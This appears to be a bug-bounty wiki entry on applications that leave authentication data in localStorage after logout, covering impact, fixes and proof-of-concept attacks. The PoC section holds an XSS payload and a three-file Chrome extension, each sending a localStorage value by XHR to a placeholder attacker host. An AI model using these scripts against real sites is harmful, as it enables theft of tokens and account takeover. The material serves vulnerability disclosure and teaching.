# What is?
Very often, applications save informations about the authenticated user into the `localStorage` of the client-browser.
The problem arises when a user logs-out it-self but the data aren't cleared from the `localStorage`, leading to the maintenance of them even if the user isn't currently logged in.

# Impact?
Simple: the `localStorage` is made by a set of files saved into a folder of the browser, and the data stored in it wont be cleared after that a user closes the browser.
So, the authenticated datas are accessible by everyone that has access to the device (in Chrome, simply go on the `Application` tab of the `Dev Tools` and you will see them), by a malware that can simply access to the files in the browsers' folders, or can be used for increase the impact of a unauthenticated XSS, that it-self isn't really dangerous; 
Making it able to access to authenticated infos, will increase the impact and ... the bounty.

# Other?
In some targets, also the cookies and the CSRF-tokens are stored in the `localStorage`;
This happens for make sure that the device which is sending certain informations/requests was the one that has previously obtained the authorization for access to them (in few words: against automated bots and authentication bypass).

However, this behavior is more dangerous than what can avoid: a normal XSS can access to the values of the cookies, but if they're protected by the `Http-Only` and `Secure` flags, can't be sent to another host via XHR ...
The `localStorage` instead, is accessible directly using JS, and the data that are stored in it can be simply obtained and sent via a XHR connection, leading possibly (if the `localStorage` stores a copy of the valueas of the cookies) to `account takeover` even if the user is `logged out`.

# Fixes?
If an application stores authenticated informations into the `localStorage` must clear always them for avoid any of the above mentioned issues. Another best solution is store the datas into the `sessionStorage`, because it expires automatically when a user closes the browser (so the data can't be obtained by a malware with access to the files of the browsers).

# Really an issue?
Like all in the `BB world`, depends ...
Personally, I've got triaged much of them chaining this issue with a `unauth XSS` or with a simple PoC like the ones below, but all depends from the program: does the program where you're going to report this issue accept or not these ways for make it exploitable?

# PoCs
I think that I've tired you enough, so ... go on the practical part ;)

### Using a unauthenticated XSS
This is the best way for obtain a valid submission, but you have to find a XSS on the website for make it work;
So, you've obtained a unauth XSS but you would like to obtain also authenticated infos like cookies for escalate the issue to an `account takeover` ?
Good, in this case, if the `localStorage` stores the data you want (like the copy of the values of the cookies), you've simply to execute this script using the XSS:

```js
var xhr = new XMLHttpRequest();
xhr.open("get", 'https://your_host?'+localStorage.the_name_of_the_attribute_to_send, true);
xhr.send();
```

Executing this code, you're going to obtain the data of the `the_name_of_the_attribute_to_send` attribute inside the `localStorage`.

### Using a malicious extensions
This is more difficult, because personally I've seen few BB programs that accept `device access or social engineering`.
However, is always good know how exploit issues in various ways ... 

So, in my case I'm providing a simple `Chrome` extension, that can obtain and send the infos.
For increase the possibility of see accepted your report using this PoC, you can provide as explication the following one: `Cookies that are protected with the security flags (Http-Only and Secure) are stored in the localStorage and so sendable via an XHR connection. A simple malicious extension, without this misconfiguration couldn't retrieve their values to an attacker`.

So, in Chrome the extensions are simply 3 files:

* The "showcase"
```json
//please delete this comment: this is the manifest, and is used for store the main infos of the extension
//like title, versions ...
{
  "name": "LocalStorage Extractor PoC",
  "version": "0.0.1",
  "manifest_version": 1,
  "description": "Getting infos from localStorage",
  "homepage_url": "https://mik317.github.io",
  "background": {
    "scripts": [
      "background.js"
    ],
    "persistent": true
  },
  "browser_action": {
    "default_title": "ExtralocalStorage"
  },
  "permissions": [
    "https://*/*",
    "http://*/*",
    "tabs"
  ]
}
```

* The "covert process"
```js
chrome.browserAction.onClicked.addListener(function (tab) {
// for the current tab, inject the "inject.js" file and execute it
   chrome.tabs.executeScript(tab.ib, {
	file: 'inject.js'
    });
});
```

* The "heart"
```js
(function() {
	var x = new XMLHttpRequest();
        x.open("get", 'https://your_host?'+localStorage.attribute_to_retrieve, true);
        x.send();
})();
```

For mount it on your browser go on the `Extension` tab, enable the `Developer Mode` and so click on `Load unpacked`: then choose the folder containing the files, and load it. (Obviously change the `value of the host` and the `attribute to retrieve`).
Go on the tab of your target, login and then logout, click on the button of the new extension ... your host will receive the infos of the `attribute`.

## Thank you :)
I've to thank @EdOverflow for this good idea, a wiki for PoCs is something very util.
I know that probably there are also some horrors in grammar, and I encourage anyone to change and correct every error ...